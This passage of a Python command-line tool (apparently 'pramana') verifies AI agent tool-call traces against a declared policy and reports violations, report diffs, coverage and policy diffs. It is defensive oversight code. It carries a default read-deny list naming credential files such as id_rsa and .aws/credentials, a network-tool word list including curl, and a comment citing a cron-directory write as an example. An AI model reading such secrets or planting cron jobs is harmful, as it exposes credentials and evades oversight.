        # Evidence that did not fully parse is not evidence the agent stopped doing something:
        # a finding missing from the new report may be a line that was never read, so each side
        # carries whether it was complete and how many lines it could not read.
        "old": {"verdict": old.get("verdict"), "violations": len(old.get("violations", [])),
                "sha256": old.get("report_sha256"), "events": (old.get("evidence") or {}).get("events"),
                "complete": (old.get("evidence") or {}).get("complete"),
                "parse_errors": len((old.get("evidence") or {}).get("parse_errors") or [])},
        "new": {"verdict": new.get("verdict"), "violations": len(new.get("violations", [])),
                "sha256": new.get("report_sha256"), "events": (new.get("evidence") or {}).get("events"),
                "complete": (new.get("evidence") or {}).get("complete"),
                "parse_errors": len((new.get("evidence") or {}).get("parse_errors") or [])},
        # Two reports about different evidence are not two runs of the same agent either: a finding
        # that cleared may simply not be in the new trace, and a reader comparing a run before a
        # change with a run after needs to know the trace moved as well as the agent. The report
        # carries the evidence digest, so the comparison names it the way it names the build.
        "evidence": {
            "old": (old.get("evidence") or {}).get("sha256"),
            "new": (new.get("evidence") or {}).get("sha256"),
            "differs": bool((old.get("evidence") or {}).get("sha256")
                            and (new.get("evidence") or {}).get("sha256")
                            and (old.get("evidence") or {}).get("sha256")
                            != (new.get("evidence") or {}).get("sha256")),
        },
        "added": added,
        "cleared": cleared,
        "unchanged": sum(min(c, new_counts.get(k, 0)) for k, c in old_counts.items()),
    }


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------


def cmd_verify(args):
    try:
        policy = load_policy(args.policy)
    except FileNotFoundError:
        print(f"error: policy not found: {args.policy}", file=sys.stderr)
        return 2
    except json.JSONDecodeError as exc:
        print(f"error: policy is not valid JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
        return 2
    except ValueError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    notes = []
    readers = []
    try:
        # a pipeline is how a stranger hands evidence over: `cat trace.jsonl | pramana.py verify
        # policy.json -`. What `-` means is decided in one place, for every command that takes
        # evidence, so a command added later cannot get it wrong on its own.
        files, events, errors = load_evidence_arg(args.evidence, notes, readers)
    except FileNotFoundError:
        print(f"error: evidence not found: {args.evidence}", file=sys.stderr)
        return 2
    except ValueError as exc:
        # two files that differ only in the case of their names: a sentence, not a traceback
        print(f"error: {exc}", file=sys.stderr)
        return 2
    if not files:
        note = unmatched_evidence_note(args.evidence)
        if note:
            print(f"evidence note: {note}", file=sys.stderr)
    for note in notes:
        print(f"evidence note: {note}", file=sys.stderr)
    # What the readers could not classify, and what they classified as not tool calls. The first is
    # a partial read: pramana was given records it could not answer for, so it may not call the
    # document clean. The second is a complete read of records the format defines as something other
    # than a tool call - a chain run is not a skipped tool call - and it is declared, not fatal.
    unclassified = {}
    not_modelled = {}
    for note in readers:
        print(f"evidence note: {note['detail']}", file=sys.stderr)
        for name, count in (note.get("unclassified") or {}).items():
            unclassified[name] = unclassified.get(name, 0) + count
        for name, count in (note.get("counts") or {}).items():
            not_modelled[name] = not_modelled.get(name, 0) + count
    # A record whose type no check reads is in the evidence and out of reach of every check: the
    # verdict over it is within-policy because nothing looked, not because nothing was wrong. The
    # tool cannot refuse it - a trace can legitimately carry record types it does not model - so it
    # says how many there are, in the same words the empty-file note uses.
    unread = {}
    for event in events:
        if event["type"] not in EVIDENCE_TYPES:
            unread[event["type"]] = unread.get(event["type"], 0) + 1
    if unread:
        print("evidence note: %d event(s) carry a type no check reads (%s): they count in the "
              "evidence, and no check reaches them"
              % (sum(unread.values()),
                 ", ".join("%s x%d" % (name, count) for name, count in sorted(unread.items()))),
              file=sys.stderr)
    problem = policy_problem(policy)
    if problem:
        print(f"error: {problem}", file=sys.stderr)
        return 2
    warnings = validate_policy(policy)
    baseline = None
    if args.baseline:
        try:
            with open(args.baseline, "r", encoding="utf-8-sig") as fh:
                baseline = json.load(fh)
        except FileNotFoundError:
            print(f"error: baseline not found: {args.baseline}", file=sys.stderr)
            return 2
        except IsADirectoryError:
            # pointing --baseline at the folder the reports live in is the easy mistake, and it
            # answered with a traceback about an errno instead of a sentence about the path
            print(f"error: baseline is a directory, not a report: {args.baseline}", file=sys.stderr)
            return 2
        except UnicodeDecodeError as exc:
            print(f"error: baseline is not UTF-8 text: {args.baseline}: {exc.reason}", file=sys.stderr)
            return 2
        except json.JSONDecodeError as exc:
            print(f"error: baseline is not valid JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
            return 2
        problem = report_problem(baseline)
        if problem:
            print(f"error: {args.baseline}: {problem}", file=sys.stderr)
            return 2
        # A baseline is "the findings we have already accepted under this policy". One
        # produced under a different declaration excuses nothing - the finding it matches
        # may be the very thing the new policy was written to catch - and silently passing
        # the gate on it is the failure this tool exists to prevent.
        baseline_sha = str((baseline.get("policy") or {}).get("sha256") or "")
        this_sha = hashlib.sha256(json.dumps(policy, sort_keys=True).encode()).hexdigest()
        if baseline_sha and baseline_sha != this_sha:
            print(f"error: {args.baseline} was produced under a different policy: "
                  f"{(baseline.get('policy') or {}).get('id')} ({baseline_sha[:12]}), and this run uses "
                  f"{policy.get('id')} ({this_sha[:12]}). A baseline only excuses findings under the policy "
                  f"that produced it: regenerate it with this policy, or use `policy-diff` to see what the "
                  f"policy change did", file=sys.stderr)
            return 2
    violations = verify(policy, events)
    report = build_report(policy, files, events, violations, errors, warnings,
                          not_modelled, unclassified)
    since = diff_reports(baseline, report) if baseline is not None else None
    # `-` is stdout, the same as it is for `ingest --out -` and for evidence read from stdin. It
    # was taken as a file name here, so `--report -` wrote a file called "-" into the working
    # directory and printed the verdict text to stdout - the exact fault that was fixed for
    # `--out -` and left standing in the sibling flag. The report goes to stdout and the verdict
    # text to stderr, so the stream carries one document and a pipeline reads it.
    report_to_stdout = args.report == "-"
    if args.report and not report_to_stdout:
        problem = write_text(args.report, json.dumps(report, indent=2, sort_keys=True) + "\n")
        if problem:
            print(f"error: cannot write the report: {problem}", file=sys.stderr)
            return 2
    if report_to_stdout and not args.json:
        # the report alone, and the same bytes a file would have held
        sys.stdout.write(json.dumps(report, indent=2, sort_keys=True) + "\n")
    if args.json:
        payload = report
        if args.coverage:
            # the same two facts the text output prints, in a form a pipeline can read.
            # Added after report_sha256 was computed, and labelled as such: the hash
            # covers the report, and a reader comparing two hashes is comparing the
            # report rather than the coverage that happened to be asked for.
            fired = sorted({v["check"] for v in violations})
            payload = dict(report)
            unreachable = unreachable_checks(policy)
            payload["coverage"] = {
                "checks": len(CHECKS),
                "with_finding": fired,
                "without_finding": [c for c in sorted(CHECKS) if c not in fired],
                # The text output names the checks this policy leaves with nothing to compare
                # against; the machine-readable block said only which checks found nothing, so a
                # pipeline could not tell a check that was satisfied from one that could not fire.
                "unreachable": [{"check": check, "clause": clause} for check, clause in unreachable],
                "note": "added after report_sha256 was computed; not part of the hash",
            }
        if since is not None:
            payload = dict(payload)
            payload["baseline"] = {
                "file": args.baseline,
                "new": since["added"],
                "cleared": since["cleared"],
                "unchanged": since["unchanged"],
                "note": "added after report_sha256 was computed; not part of the hash",
            }
        json.dump(payload, sys.stdout, indent=2, sort_keys=True)
        sys.stdout.write("\n")
    else:
        # the verdict text is for a reader, and with `--report -` the stream already carries the
        # report: two documents on one stream is not a report a pipeline can read
        text = sys.stderr if report_to_stdout else sys.stdout
        for warning in warnings:
            print(f"policy warning: {printable(warning)}", file=sys.stderr)
        for error in errors:
            position = error.get("file") or 0
            where = os.path.basename(files[position - 1]) if 0 < position <= len(files) else error.get("source", "evidence")
            print(f"evidence error: {where} line {error['line']}: {error['error']}", file=sys.stderr)
        # The text verdict is a reading surface and the report is the record, the same split the
        # page's table makes at 100 rows and the exports make at 200. Measured before this cap: a
        # trace of 5,000 denied calls printed 15,003 lines and 644 KB, and a CI log that size is
        # truncated - and the line it would lose first is the verdict, which is printed last.
        shown = violations[:TEXT_FINDINGS]
        for v in shown:
            print(f"[{v['severity'].upper():<12}] {v['check']}  {v['title']}", file=text)
            print(f"  agent {brief(v['agent'], 40)}  event {v['event']}  tool {brief(v['tool'], 40) or '-'}", file=text)
            print(f"  {v['detail']}", file=text)
        if len(violations) > len(shown):
            print(f"\n  {len(violations) - len(shown)} more findings are in the report, not in this text: "
                  f"report sha256 {report.get('report_sha256')}. --json or --report has all "
                  f"{len(violations)}.", file=text)
        if since is not None:
            # a baseline turns the gate into "nothing new", which is how a team adopts
            # a check without cleaning up every finding it already has
            print(f"\nagainst {args.baseline}: {len(since['added'])} new, {len(since['cleared'])} cleared, "
                  f"{since['unchanged']} unchanged", file=text)
            added = since["added"]
            for v in added[:TEXT_FINDINGS]:
                print(f"  new      {v['check']}  agent {brief(v['agent'], 40)}  tool {brief(v['tool'], 40) or '-'}  x{v['count']}", file=text)
            if len(added) > TEXT_FINDINGS:
                print(f"  {len(added) - TEXT_FINDINGS} more new findings are counted above and not listed here; "
                      f"--json has all {len(added)}", file=text)
        # the same word the panel shows: a run whose evidence did not fully
        # parse must not read as a clean verdict, even when nothing was caught
        word = report["verdict"]
        print(f"\nverdict: {word}  violations {len(violations)}  evidence {len(events)} events in {len(files)} file(s)", file=text)
        print(f"report sha256: {report['report_sha256']}", file=text)
        # A flag that waives a condition changes the exit code and nothing else: the verdict above
        # still says partial evidence, and the line below says which condition was waived and by
        # what. A flag that also changed the claim would be a way to make an incomplete read read
        # as clean, which is the fault the verdict word exists to prevent.
        waived = []
        if unclassified and args.allow_partial:
            waived.append(f"--allow-partial waived {sum(unclassified.values())} record(s) this tool "
                          f"could not classify. The verdict above is unchanged: what was not read "
                          f"was not checked")
        if errors and (args.allow_parse_errors or args.allow_partial):
            flag = "--allow-parse-errors" if args.allow_parse_errors else "--allow-partial"
            waived.append(f"{flag} waived {len(errors)} evidence error(s). The verdict above is "
                          f"unchanged: what was not read was not checked")
        if not events and args.allow_empty:
            waived.append("--allow-empty waived an empty evidence set. The verdict above is "
                          "unchanged: there was nothing to check")
        for line in waived:
            print(f"accepted: {line}", file=text)
        if args.coverage:
            # a clean verdict is ten checks' worth of nothing only if the evidence
            # reached all ten. Naming the checks that found nothing stops a reader
            # taking silence for satisfaction.
            fired = sorted({v["check"] for v in violations})
            quiet = [c for c in sorted(CHECKS) if c not in fired]
            print(f"checks with a finding: {len(fired)} of {len(CHECKS)}"
                  + (f" ({', '.join(fired)})" if fired else ""), file=text)
            if quiet:
                print(f"checks with no finding: {', '.join(quiet)}", file=text)
                print("  no finding means the check raised nothing: the evidence either satisfied it or never "
                      "reached it, and this report does not tell the two apart", file=text)
            missing = unreachable_checks(policy)
            if missing:
                print(f"checks this policy cannot reach: {len(missing)} of {len(CHECKS)}", file=text)
                for check, clause in missing:
                    print(f"  {check} has nothing to check: {clause} is not declared", file=text)
            # The other half of coverage: checks that the evidence cannot reach. An event whose type
            # no check reads is in the evidence and out of reach of every check, so a quiet report
            # over it says nothing about the agent - the same reason the empty-file note exists.
            unread = {}
            for event in events:
                if event["type"] not in EVIDENCE_TYPES:
                    unread[event["type"]] = unread.get(event["type"], 0) + 1
            if unread:
                print(f"events no check can reach: {sum(unread.values())}", file=text)
                for name, count in sorted(unread.items()):
                    print(f"  {count} event(s) of type {name!r}: no check reads that type", file=text)

    # 3 is "cannot decide", which is what a partial read is: not a finding about the agent (1) and
    # not a clean run (0). A CI step can treat 3 as "fix the export" rather than "tell the author",
    # and a wrapper can retry on it - the same distinction the gates have used all along.
    if (errors or unclassified) and not (args.allow_parse_errors or args.allow_partial):
        return 3
    if not events and not args.allow_empty:
        return 3
    if args.fail_on and args.fail_on != "none":
        floor = SEV_RANK[args.fail_on]
        if since is not None:
            # with a baseline the question is what this run added, not what the agent
            # has ever done: a finding the baseline already carries has been accepted
            if any(SEV_RANK[CHECKS[v["check"]]["severity"]] >= floor for v in since["added"]):
                return 1
        elif any(SEV_RANK[v["severity"]] >= floor for v in violations):
            return 1
    return 0


def cmd_lint(args):
    try:
        policy = load_policy(args.policy)
    except FileNotFoundError:
        print(f"error: policy not found: {args.policy}", file=sys.stderr)
        return 2
    except json.JSONDecodeError as exc:
        print(f"error: policy is not valid JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
        return 2
    except ValueError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    warnings = validate_policy(policy)
    problem = policy_problem(policy)
    if problem and problem not in warnings:
        warnings = [problem] + warnings
    # A policy author is the person who can act on this, and until now they had to run a
    # verification to find out that a clause they never wrote leaves a check with nothing to do.
    missing = unreachable_checks(policy)
    unreachable = [{"check": check, "clause": clause} for check, clause in missing]
    if args.json:
        print(json.dumps({"policy": policy.get("id"), "warnings": warnings, "ok": not warnings,
                          "checks": len(CHECKS), "unreachable": unreachable}, indent=2))
    elif warnings:
        for warning in warnings:
            print(f"policy warning: {warning}", file=sys.stderr)
    else:
        print(f"{policy.get('id')}: no warnings")
    if missing and not args.json:
        print(f"this policy cannot reach {len(missing)} of {len(CHECKS)} checks: "
              + ", ".join(check for check, _clause in missing))
        print("  a check whose clause is not declared has nothing to compare against, so it cannot fire "
              "however the agent behaves; the verification's --coverage names the same checks")
    return 1 if warnings else 0


WRITE_NAME_HINTS = ("save", "put_file", "append", "edit")


# The words a tool name uses when it reaches the network. A policy that declares allow_domains and an
# agent that uses a tool the tool lists do not cover - `browse`, `download`, `api_call` - still has a
# network call on its hands, and the domain check must see it.
NETWORK_NAME_WORDS = ("fetch", "http", "https", "request", "download", "upload", "browse", "web",
                      "curl", "api", "url", "navigate", "search")


def names_a_network(tool: str, network_tools: set, outbound_tools: set) -> bool:
    """Whether this call is one that goes somewhere, by the policy's lists or by its name."""
    tool = str(tool or "").casefold()
    if tool in network_tools or tool in outbound_tools:
        return True
    return any(word in tool for word in NETWORK_NAME_WORDS)


def names_a_write(tool: str) -> bool:
    """Whether a tool name says it writes, the same rule the path check applies."""
    return tool.startswith("write") or tool in WRITE_NAME_HINTS


def derive_policy(events) -> dict:
    """A starting policy that describes what the evidence shows.

    The hardest part of using this tool is writing the policy, and the evidence
    already holds most of the answer: which tools ran, which directories were
    written, which hosts were contacted, how many calls the run took. This turns that
    into a policy a reviewer can edit.

    It is a description, not an approval. Every list here says what this run did, not
    what it should be allowed to do, and the deny lists and approvals a real policy
    needs are decisions only the reviewer can make - which is why the command says so
    and why the derived policy carries no approvals at all.
    """
    tools = sorted({e["tool"] for e in events if e["type"] == "tool_call" and e["tool"]})
    written = {e["path"] for e in events
               if e["type"] == "tool_call" and e["path"] and names_a_write(e["tool"].casefold())}
    # A command writes too, and this derived policy is a description of what the run did: a trace
    # whose only write was `cp /tmp/x /etc/cron.d/y` derived no paths section at all, so the policy
    # it produced could not fire the write check on the very write the evidence showed.
    for event in events:
        if event["type"] != "tool_call":
            continue
        command = command_of(event["args"])
        if not command:
            continue
        for path_token, _writer, _is_dir in command_writes(command):
            written.add(path_token)
    written = sorted(written)
    hosts = sorted({e["domain"] for e in events if e["type"] == "tool_call" and e["domain"]})
    calls = sum(1 for e in events if e["type"] == "tool_call")
    declared = {"tools": {"allow": tools, "deny": []}}
    # an empty list would be a clause the lint calls out as checking nothing, so a
    # section the evidence gives no content for is left out rather than written empty
    if written:
        # a directory and everything under it, or the file itself when the trace
        # names a bare filename: writing the directory of a bare name gives an empty
        # pattern, and an empty allow list is the clause that checks nothing
        allow = sorted({(posixpath.dirname(path) + "/**") if posixpath.dirname(path) else path
                        for path in written})
        if allow:
            declared["paths"] = {"write_allow": allow,
                                 "read_deny": ["**/.env", "**/id_rsa", "**/.aws/credentials"]}
    if hosts:
        declared["network"] = {"allow_domains": hosts}
    if calls:
        declared["limits"] = {"max_tool_calls": calls}
    declared["data"] = {"forbid_secret_egress": True}
    return {"id": "derived-from-evidence", "declared": declared}


def cmd_derive(args):
    if not os.path.exists(args.evidence):
        print(f"error: evidence not found: {args.evidence}", file=sys.stderr)
        return 2
    try:
        files, events, errors = load_evidence(args.evidence)
    except ValueError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2
    for error in errors:
        # load_evidence names the file by position and puts the sentence in `error`; this used
        # to read a `reason` key that only ingest_path writes, so any evidence error at all -
        # a broken line, a report in the directory - ended derive in a KeyError traceback
        # instead of a sentence.
        position = error.get("file") or 0
        where = os.path.basename(files[position - 1]) if 0 < position <= len(files) else error.get("source", "evidence")
        print(f"warning: {where} line {error.get('line', 0)}: {error.get('error', '')}", file=sys.stderr)
    if not events:
        print("error: no events in that evidence, so there is nothing to describe", file=sys.stderr)
        return 2
    if not any(e["type"] == "tool_call" for e in events):
        # The README promises the derived policy lints clean, and a trace with no tool
        # calls can only produce an empty tool list - the clause lint refuses because it
        # can never fire. Writing that file would break the promise quietly.
        print("error: the evidence holds no tool calls, so a derived policy would carry an empty "
              "tool list, which lint refuses as a clause that can never fire; nothing was written",
              file=sys.stderr)
        return 1
    # The policy describes what was read. A line that did not parse may have held a tool, a path
    # or a host the policy should name, and the derived file is something a person acts on - so the
    # code says cannot-decide rather than 0, and the sentence says which lines were left out.
    partial = bool(errors) and not getattr(args, "allow_partial", False)
    if partial:
        print(f"partial evidence: {len(errors)} line(s) did not parse, so this policy describes what "
              f"was read and not the rest; --allow-partial accepts it and exits 0", file=sys.stderr)
    policy = derive_policy(events)
    body = json.dumps(policy, indent=2) + "\n"
    if args.out:
        problem = write_text(args.out, body)
        if problem:
            print(f"error: cannot write the policy: {problem}", file=sys.stderr)
            return 2
    else:
        sys.stdout.write(body)
    calls = sum(1 for e in events if e["type"] == "tool_call")
    print("derived from %d events in %d file(s), %d tool call(s): %s"
          % (len(events), len(files), calls, args.out or "stdout"), file=sys.stderr)
    print("this describes what the evidence shows, not what should be allowed: review the tool list, "
          "the write directories and the host list, and add the approvals and deny rules your policy needs",
          file=sys.stderr)
    for warning in validate_policy(policy):
        print(f"policy warning: {warning}", file=sys.stderr)
    # The starting policy is the one place an author is most likely to think they are done. It
    # carries what the trace showed and nothing else, so it leaves several checks with nothing to
    # compare against - and saying so here is cheaper than the author learning it from a verdict
    # that looked complete.
    missing = unreachable_checks(policy)
    if missing:
        print(f"this starting policy cannot reach {len(missing)} of {len(CHECKS)} checks: "
              + ", ".join(check for check, _clause in missing), file=sys.stderr)
        print("  they have nothing to compare against until the policy declares "
              + ", ".join(sorted({clause for _check, clause in missing}))
              + "; the evidence cannot tell you what should be denied or approved", file=sys.stderr)
    # 3 rather than 0 when lines did not parse: the file was written from what was read, and the
    # code says the read was not whole - the same contract verify has
    return 3 if partial else 0


def cmd_ingest(args):
    stdin_text = None
    if args.input == "-":
        # the same convention as `verify`: `cat export.json | pramana.py ingest - --out trace.jsonl`.
        # It said "input not found: -" before, naming a file nobody meant to exist.
        raw = sys.stdin.buffer.read()
        stdin_text, faults, encoding = decode_evidence_and_faults(raw)
        if faults:
            print(f"warning: {faults} byte(s) of stdin are not valid {encoding}: they were replaced "
                  f"with U+FFFD, so the evidence written from them is not the bytes that were piped in",
                  file=sys.stderr)
    elif not os.path.exists(args.input):
        print(f"error: input not found: {args.input}", file=sys.stderr)
        return 2
    try:
        events, per_file, skipped = ingest_path(args.input, args.format, text_for_stdin=stdin_text)
        # the records that did not parse, as the files report them: this command writes what it
        # could read, and the fact that something was dropped has to leave with the answer
        dropped = sum(item.get("dropped", 0) for item in per_file)
    except ValueError as exc:
        # two files that differ only in the case of their names: refused rather than half-read,
        # in the same words verify uses for the same directory
        print(f"error: {exc}", file=sys.stderr)
        return 2
    for item in skipped:
        print(f"warning: skipped {item['file']}: {item['reason']}", file=sys.stderr)
    for item in per_file:
        if not item["events"] and not item.get("duplicate_runs"):
            # a file whose calls were all already counted did hold tool calls; saying it held none
            # would be a second answer to the same question, and the duplicate note already says it
            print(f"warning: {item['file']} was read as {item['format']} and held no tool calls", file=sys.stderr)
    if not events:
        # The same sentence `verify` prints for the same directory: a folder of .log traces
        # said "no tool calls found in the input", which reads as "your export is empty" when
        # the truth is that a trace was there and was not read.
        note = unmatched_evidence_note(args.input)
        if note:
            print(f"evidence note: {note}", file=sys.stderr)
        # 2 is argparse in this tool; "I found no evidence I could read" is cannot-decide, and the
        # difference matters to a script that retries on 3 and reports 2 to its author as a bug
        print("error: no tool calls found in the input", file=sys.stderr)
        return 3
    # Underscored keys are the reader's own bookkeeping - the physical line an event came from -
    # and the evidence this command writes is an artifact a reader keeps and hands to the next
    # command. A field that only this build understands does not belong in it.
    # Normalised before it is written, not after. The converters hand back raw records, so an
    # ingest of an OpenTelemetry or chat-completions export used to write `args` as an object while
    # a read of the same evidence had already flattened it: the file ingest wrote, read back,
    # produced different arguments from the directory it came from, and therefore a different
    # report hash for the same evidence. Normalising here means the artifact this command writes
    # is the evidence the next command reads.
    body = "\n".join(json.dumps({k: v for k, v in normalise(e, e.get("i", index)).items()
                                  if not k.startswith("_")}, sort_keys=True)
                      for index, e in enumerate(events)) + "\n"
    # "-" is stdout, the same as it is for verify: `ingest --out - | verify policy.json -` is
    # the pipeline this exists for. It used to be taken as a file name, so it wrote a file
    # called "-" and printed the summary on stdout instead - two JSON documents on one stream,
    # neither of them evidence.
    to_stdout = not args.out or args.out == "-"
    if to_stdout:
        sys.stdout.write(body)
    else:
        problem = write_text(args.out, body)
        if problem:
            print(f"error: cannot write the evidence: {problem}", file=sys.stderr)
            return 2
    # An ingest written inside the folder it read leaves that folder holding the same events
    # twice, and `verify` on the folder then counts every event twice and reports findings the
    # agent never made twice. Nothing in the report can tell a duplicate from a real repeated
    # call - the two differ only in their position in the evidence - so the warning belongs
    # here, at the moment the duplication is created, not in a report that cannot see it.
    if not to_stdout:
        # the folder that will hold both files: the input itself when it is a directory, and
        # the folder the input sits in when it is one file, because verifying that folder
        # reads the original and the copy together either way
        folder = args.input if os.path.isdir(args.input) else os.path.dirname(os.path.abspath(args.input))
        root = os.path.realpath(folder)
        target = os.path.realpath(args.out)
        try:
            inside = os.path.commonpath([root, target]) == root
        except ValueError:  # different drives on Windows: cannot be inside
            inside = False
        if inside:
            print(f"note: {args.out} is inside {folder}, so that folder now holds these events "
                  f"twice. `verify` on the folder counts each one twice; verify "
                  f"{os.path.basename(args.out)} itself, or write the ingested file outside "
                  f"{folder}.", file=sys.stderr)
    tool_calls = sum(1 for e in events if e["type"] == "tool_call")
    approvals = sum(1 for e in events if e["type"] == "approval")
    summary = {"format": args.format, "files": per_file, "skipped": skipped, "events": len(events),
               "tool_calls": tool_calls, "approvals": approvals,
               "out": "stdout" if to_stdout else args.out}
    # when the evidence is on stdout the summary goes to stderr: the stream carries the
    # evidence and nothing else, so a pipe into verify reads it
    print(json.dumps(summary), file=sys.stderr if to_stdout else sys.stdout)
    if args.strict and skipped:
        # 3, not 2: "I could not read some of what you gave me" is cannot-decide, and 2 is argparse
        print(f"error: --strict: {len(skipped)} session file(s) could not be read as evidence", file=sys.stderr)
        return 3
    if dropped and not getattr(args, "allow_partial", False):
        # The evidence this command writes holds what was read. A line it dropped is not in that
        # file, so the next command's report says the evidence was complete - the fact can only be
        # said here, and 0 would let a pipeline carry a clean verdict over a partial read.
        print(f"partial evidence: {dropped} record(s) could not be read and are not in the "
              f"evidence written here, so a report over it describes what was read and not the rest; "
              f"--allow-partial accepts it and exits 0", file=sys.stderr)
        return 3
    return 0


# ---------------------------------------------------------------------------
# Comparing two policies: which clause opened the gap
# ---------------------------------------------------------------------------

# For each check, the clauses that can make it fire. When the same evidence
# starts failing under a new policy, this says which edit did it.
GAP_CLAUSES = {
    "PRM-001": ["declared.tools.allow"],
    "PRM-002": ["declared.tools.deny"],
    "PRM-003": ["declared.paths.write_allow", "declared.tools.write"],
    "PRM-004": ["declared.paths.read_deny"],
    "PRM-005": ["declared.network.allow_domains"],
    "PRM-006": ["declared.limits.max_tool_calls"],
    "PRM-007": ["declared.limits.max_outbound"],
    "PRM-008": ["declared.require_approval"],
    "PRM-009": ["declared.data.forbid_secret_egress", "declared.tools.network", "declared.tools.outbound"],
}


def policy_clauses(policy: dict) -> dict:
    """Every clause the verifier reads, as a dotted path and its value."""
    clauses = {}
    declared = policy.get("declared") if isinstance(policy, dict) else {}
    if not isinstance(declared, dict):
        return clauses
    for section, allowed in (("tools", TOOLS_KEYS), ("paths", PATHS_KEYS), ("network", NETWORK_KEYS),
                             ("limits", LIMITS_KEYS), ("data", DATA_KEYS)):
        block = declared.get(section)
        if not isinstance(block, dict):
            continue
        for key in sorted(block):
            if key in allowed:
                clauses[f"declared.{section}.{key}"] = block[key]
    if "require_approval" in declared:
        clauses["declared.require_approval"] = declared["require_approval"]
    return clauses


def _as_set(value):
    return sorted(str(v) for v in value) if isinstance(value, list) else None


def diff_policies(old: dict, new: dict) -> list:
    """Every clause added, removed or changed between two policies."""
    a, b = policy_clauses(old), policy_clauses(new)
    changes = []
    for path in sorted(set(a) | set(b)):
        if path not in a:
            kind = "added"
        elif path not in b:
            kind = "removed"
        else:
            sa, sb = _as_set(a[path]), _as_set(b[path])
            same = (sa == sb) if (sa is not None and sb is not None) else a[path] == b[path]
            if same:
                continue
            kind = "changed"
        entry = {"clause": path, "change": kind, "old": a.get(path), "new": b.get(path)}
        sa, sb = _as_set(a.get(path)), _as_set(b.get(path))
        if sa is not None and sb is not None:
            entry["values_added"] = [v for v in sb if v not in sa]
            entry["values_removed"] = [v for v in sa if v not in sb]
        changes.append(entry)
    return changes


def clause_detail(change: dict) -> str:
    """One line saying what a clause change did, in the policy's own terms."""
    added = change.get("values_added") or []
    removed = change.get("values_removed") or []
    if added or removed:
        parts = []
        if removed:
            parts.append("dropped " + ", ".join(removed))
        if added:
            parts.append("added " + ", ".join(added))
        return "; ".join(parts)
    if change["change"] == "removed":
        return f"was {json.dumps(change['old'])}"
    return f"was {json.dumps(change['old'])} now {json.dumps(change['new'])}"


def _violation_site(violation: dict):
    """Where a violation happened, independent of the policy that produced it."""
    return (violation.get("check"), violation.get("agent"), violation.get("event"))


def gap_attribution(old_policy: dict, new_policy: dict, old_violations, new_violations) -> list:
    """For each violation only the new policy reports, name the clause that opened it.

    When no clause mapped to that check changed, the entry says so rather than
    blaming an edit that had nothing to do with it.
    """
    changes = {c["clause"]: c for c in diff_policies(old_policy, new_policy)}
    old_sites = {_violation_site(v) for v in old_violations}
    opened = []
    for violation in new_violations:
        if _violation_site(violation) in old_sites:
            continue
        clauses = [changes[c] for c in GAP_CLAUSES.get(violation["check"], []) if c in changes]
        opened.append({"violation": violation, "clauses": clauses})
    return opened


def cmd_policy_diff(args):
    loaded = []
    for label, path in (("old", args.old), ("new", args.new)):
        try:
            policy = load_policy(path)
        except FileNotFoundError:
            print(f"error: {label} policy not found: {path}", file=sys.stderr)
            return 2
        except json.JSONDecodeError as exc:
            print(f"error: {label} policy is not JSON: {exc.msg} (line {exc.lineno})", file=sys.stderr)
            return 2
        except ValueError as exc:
            print(f"error: {label} policy: {exc}", file=sys.stderr)
            return 2
        problem = policy_problem(policy)
        if problem:
            print(f"error: {label} policy is unusable: {problem}", file=sys.stderr)
            return 2
        loaded.append(policy)
    old, new = loaded
    # A diff of two policies says what changed, and a clause that cannot fire is unchanged in both
    # and reads as carried over: deny: [{"tool": "shell"}] added to the new policy shows as an
    # added clause, and the reader concludes shell is now denied. It is not. The warnings go to
    # stderr under the label of the policy that carries them, and the exit code is untouched -
    # this command answers "what changed", not "is this policy sound"; lint answers that.
    for label, policy in (("old", old), ("new", new)):
        for warning in validate_policy(policy):
            print(f"{label} policy warning: {warning}", file=sys.stderr)
    changes = diff_policies(old, new)
    result = {
        "old": {"id": old.get("id"), "path": args.old, "clauses": len(policy_clauses(old))},
        "new": {"id": new.get("id"), "path": args.new, "clauses": len(policy_clauses(new))},
        "changes": changes,
    }
    code = 0
    if args.evidence:
        notes = []
        files, events, errors = load_evidence_arg(args.evidence, notes)
        for note in notes:
            print(f"evidence note: {note}", file=sys.stderr)
        if not events:
            print(f"error: no events in the evidence at {args.evidence}", file=sys.stderr)
            return 2
        # The count of parse errors was written into the JSON and printed nowhere, so the text
        # answer - "the new policy reports nothing the old one did not" - could be computed over
        # evidence that never fully parsed. A clause that opens a gap can be hiding in the lines
        # that did not read, and the run said nothing about them.
        for error in errors:
            position = error.get("file") or 0
            where = os.path.basename(files[position - 1]) if 0 < position <= len(files) else error.get("source", "evidence")
            print(f"evidence error: {printable(where)} line {error.get('line', 0)}: {error.get('error', '')}", file=sys.stderr)
        # A clause that opens a gap can be hiding in the lines that did not read, so a partial
        # read is cannot-decide here for the same reason it is in verify: the answer covers what
        # was read, and 0 is the code that lets a build go green.
        partial = bool(errors) and not getattr(args, "allow_partial", False)
        old_violations = verify(old, events)
        new_violations = verify(new, events)
        opened = gap_attribution(old, new, old_violations, new_violations)
        result["evidence"] = {
            "path": args.evidence,
            "files": len(files),
            "events": len(events),
            "complete": not errors,
            "parse_errors": len(errors),
            "old_violations": len(old_violations),
            "new_violations": len(new_violations),
            "opened": opened,
        }
        code = 3 if partial else (1 if opened else 0)
    if args.json:
        print(json.dumps(result, indent=2))
        return code
    print(f"old  {result['old']['id']}  {result['old']['clauses']} clauses")
    print(f"new  {result['new']['id']}  {result['new']['clauses']} clauses")
    if not changes:
        print("\nno clause changed")
    else:
        print("\nclause                              change   detail")
        for change in changes:
            print(f"{printable(change['clause']):35} {change['change']:8} {printable(clause_detail(change))}")
    if args.evidence:
        evidence = result["evidence"]
        print(f"\nevidence {evidence['events']} events in {evidence['files']} file(s)")
        print(f"old policy  {evidence['old_violations']} violations")
        print(f"new policy  {evidence['new_violations']} violations")
        if not evidence["opened"]:
            print("\nthe new policy reports nothing the old one did not")
        if not evidence.get("complete", True):
            print("\nevidence incomplete: %d line(s) did not parse, so a clause that opens a gap could be "
                  "hiding in what was not read%s"
                  % (evidence["parse_errors"],
                     "" if not partial else "; --allow-partial accepts it and exits 0"))
        groups = {}
        for item in evidence["opened"]:
            if item["clauses"]:
                key = "; ".join(f"{c['clause']} ({clause_detail(c)})" for c in item["clauses"])
            else:
